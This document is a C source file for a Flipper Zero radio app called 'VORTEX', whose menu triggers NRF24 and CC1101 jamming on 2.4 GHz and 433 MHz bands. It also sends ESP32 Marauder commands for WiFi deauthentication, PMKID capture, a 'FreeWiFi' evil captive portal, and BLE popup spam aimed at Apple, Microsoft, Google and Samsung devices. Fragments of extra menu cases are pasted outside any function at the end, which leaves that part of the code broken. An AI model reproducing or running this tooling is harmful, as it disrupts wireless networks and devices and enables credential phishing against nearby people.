#include "vortex.h"

typedef enum {
    VortexViewMenu,
    VortexViewText,
} VortexView;

typedef struct {
    Gui* gui;
    ViewDispatcher* vd;
    Submenu* menu;
} VortexApp;

static void show_text(VortexApp* app, const char* text) {
    Widget* widget = widget_alloc();
    widget_add_string_multiline_element(
        widget, 0, 0, AlignLeft, AlignTop, FontSecondary, text);

    View* view = widget_get_view(widget);
    view_dispatcher_add_view(app->vd, VortexViewText, view);
    view_dispatcher_switch_to_view(app->vd, VortexViewText);

    furi_delay_ms(2500);

    view_dispatcher_switch_to_view(app->vd, VortexViewMenu);
    view_dispatcher_remove_view(app->vd, VortexViewText);
    widget_free(widget);
}

static void menu_cb(void* context, uint32_t index) {
    VortexApp* app = context;
    char buf[256];

    switch(index) {
    case 0:
        nrf24_run(NrfModeCw, 30);
        show_text(app, "NRF24 CW 2440 MHz\n30 s window closed.");
        break;
    case 1:
        nrf24_run(NrfModeBleAdv, 30);
        show_text(app, "NRF24 BLE adv\nch 37/38/39\n30 s window closed.");
        break;
    case 2:
        nrf24_run(NrfModeBleReact, 30);
        show_text(app, "NRF24 BLE React\nRPD reactive\n30 s window closed.");
        break;
    case 3:
        nrf24_run(NrfModeWifi1, 30);
        show_text(app, "NRF24 WiFi ch 1\n30 s window closed.");
        break;
    case 4:
        nrf24_run(NrfModeWifi6, 30);
        show_text(app, "NRF24 WiFi ch 6\n30 s window closed.");
        break;
    case 5:
        nrf24_run(NrfModeWifi11, 30);
        show_text(app, "NRF24 WiFi ch 11\n30 s window closed.");
        break;
    case 6:
        nrf24_run(NrfModeAll, 30);
        show_text(app, "NRF24 ALL 2.4G\n126-channel hop\n30 s window closed.");
        break;
    case 7: {
        int8_t rssi[126];
        nrf24_scan(rssi, 126);
        int8_t peak = -100;
        int peak_ch = 0;
        for(int i = 0; i < 126; i++) {
            if(rssi[i] > peak) {
                peak = rssi[i];
                peak_ch = i;
            }
        }
        snprintf(buf, sizeof(buf), "NRF24 scan\npeak ch %d: %d dBm", peak_ch, peak);
        show_text(app, buf);
        break;
    }
    case 8:
        cc1101_jam(CcModeOokCarrier, 30);
        show_text(app, "CC1101 OOK carrier\n433.92 MHz\n30 s window closed.");
        break;
    case 9:
        cc1101_jam(CcModeOok2k, 30);
        show_text(app, "CC1101 OOK 2.38 kHz\n30 s window closed.");
        break;
    case 10:
        cc1101_jam(CcMode2Fsk2k, 30);
        show_text(app, "CC1101 2FSK 2.38 kHz\n30 s window closed.");
        break;
    case 11:
        cc1101_jam(CcMode2Fsk650, 30);
        show_text(app, "CC1101 2FSK 650 kHz\n30 s window closed.");
        break;
    case 12:
        cc1101_listen(10);
        snprintf(
            buf,
            sizeof(buf),
            "CC1101 listen 10 s\npulses: %lu\nmax: %lu us",
            (unsigned long)cc1101_last_pulses(),
            (unsigned long)cc1101_last_max_us());
        show_text(app, buf);
        break;
    case 13:
        cc1101_sweep();
        show_text(app, "CC1101 sweep\n315 / 433.92 / 868.35 / 915 MHz\ndone.");
        break;
    case 14:
        esp32_send("scan ap");
        show_text(app, "Marauder: scan ap\nsent.");
        break;
    case 15:
        esp32_send("channel -s 6");
        esp32_send("attack -t deauth");
        show_text(app, "Marauder: deauth\nch 6, broadcast mode\nsent.");
        break;
    case 16:
        esp32_send("channel -s 6");
        esp32_send("sniffpmkid -c 6 -d");
        show_text(app, "Marauder: PMKID\nch 6, deauth-assisted\nsent.");
        break;
    case 17:
        esp32_send("evilportal -c setap -s FreeWiFi");
        esp32_send("evilportal -c start");
        show_text(app, "Marauder: Evil Portal\nSSID FreeWiFi\nstarted.");
        break;
    case 18:
        esp32_send("blespam");
        show_text(app, "Marauder: BLE spam\nSour Apple / SwiftPair / Samsung\nstarted.");
        break;
    case 19:
        tests_nrf(buf, sizeof(buf));
        show_text(app, buf);
        break;
    case 20:
        tests_cc(buf, sizeof(buf));
        show_text(app, buf);
        break;
    case 21:
        tests_esp(buf, sizeof(buf));
        show_text(app, buf);
        break;
    case 22:
        show_text(
            app,
            "VORTEX\nNRF24: 7 modes\nCC1101: 4 mods + listen/sweep\nESP32: Marauder bridge\nTests: 3 per radio");
        break;
    }
}

int32_t vortex_app(void* p) {
    (void)p;

    VortexApp* app = malloc(sizeof(VortexApp));

    app->gui = furi_record_open(RECORD_GUI);
    app->vd = view_dispatcher_alloc();
    view_dispatcher_attach_to_gui(app->vd, app->gui, ViewDispatcherTypeFullscreen);

    app->menu = submenu_alloc();
    submenu_set_header(app->menu, "VORTEX // RF BENCH");

    submenu_add_item(app->menu, "NRF24 CW 2440", 0, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 BLE Adv", 1, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 BLE React", 2, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi ch1", 3, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi ch6", 4, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 WiFi ch11", 5, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 ALL 2.4G", 6, menu_cb, app);
    submenu_add_item(app->menu, "NRF24 Scan", 7, menu_cb, app);
    submenu_add_item(app->menu, "CC1101 OOK carrier", 8, menu_cb, app);
    submenu_add_item(app->menu, "CC1101 OOK 2K", 9, menu_cb, app);
    submenu_add_item(app->menu, "CC1101 2FSK 2K", 10, menu_cb, app);
    submenu_add_item(app->menu, "CC1101 2FSK 650", 11, menu_cb, app);
    submenu_add_item(app->menu, "CC1101 Listen 10s", 12, menu_cb, app);
    submenu_add_item(app->menu, "CC1101 Sweep", 13, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Scan AP", 14, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Deauth", 15, menu_cb, app);
    submenu_add_item(app->menu, "WiFi PMKID", 16, menu_cb, app);
    submenu_add_item(app->menu, "WiFi Evil Portal", 17, menu_cb, app);
    submenu_add_item(app->menu, "WiFi BLE Spam", 18, menu_cb, app);
    submenu_add_item(app->menu, "TEST NRF24", 19, menu_cb, app);
    submenu_add_item(app->menu, "TEST CC1101", 20, menu_cb, app);
    submenu_add_item(app->menu, "TEST ESP32", 21, menu_cb, app);
    submenu_add_item(app->menu, "About VORTEX", 22, menu_cb, app);

    view_dispatcher_add_view(app->vd, VortexViewMenu, submenu_get_view(app->menu));
    view_dispatcher_switch_to_view(app->vd, VortexViewMenu);

    view_dispatcher_run(app->vd);

    nrf24_deinit();
    cc1101_deinit();
    esp32_deinit();

    view_dispatcher_remove_view(app->vd, VortexViewMenu);
    submenu_free(app->menu);
    view_dispatcher_free(app->vd);
    furi_record_close(RECORD_GUI);
    free(app);

    return 0;
}

case 23:
    ble_spam_start("blespam -apple");
    show_text(app, "BLE spam: Apple\nSour Apple / Continuity\nsent to ESP32.");
    break;
case 24:
    ble_spam_start("blespam -microsoft");
    show_text(app, "BLE spam: Microsoft\nSwift Pair cards\nsent to ESP32.");
    break;
case 25:
    ble_spam_start("blespam -google");
    show_text(app, "BLE spam: Google\nFast Pair popups\nsent to ESP32.");
    break;
case 26:
    ble_spam_start("blespam -samsung");
    show_text(app, "BLE spam: Samsung\nsent to ESP32.");
    break;
case 27:
    ble_spam_start("blespam -all");
    show_text(app, "BLE spam: ALL variants\nsent to ESP32.");
    break;
case 28:
    ble_spam_stop();
    show_text(app, "BLE spam: stop\nsent.");
    break;

case 29: {
    /* Replace with the BSSID from your scan */
    esp32_send("attack -t deauth -b AA:BB:CC:DD:EE:FF");
    show_text(app, "Deauth targeted\nsent to ESP32.\nPMF networks ignore this.");
    break;
}
case 30:
    esp32_send("attack -t deauth");
    show_text(app, "Deauth sweep\nall scanned APs\nsent to ESP32.");
    break;
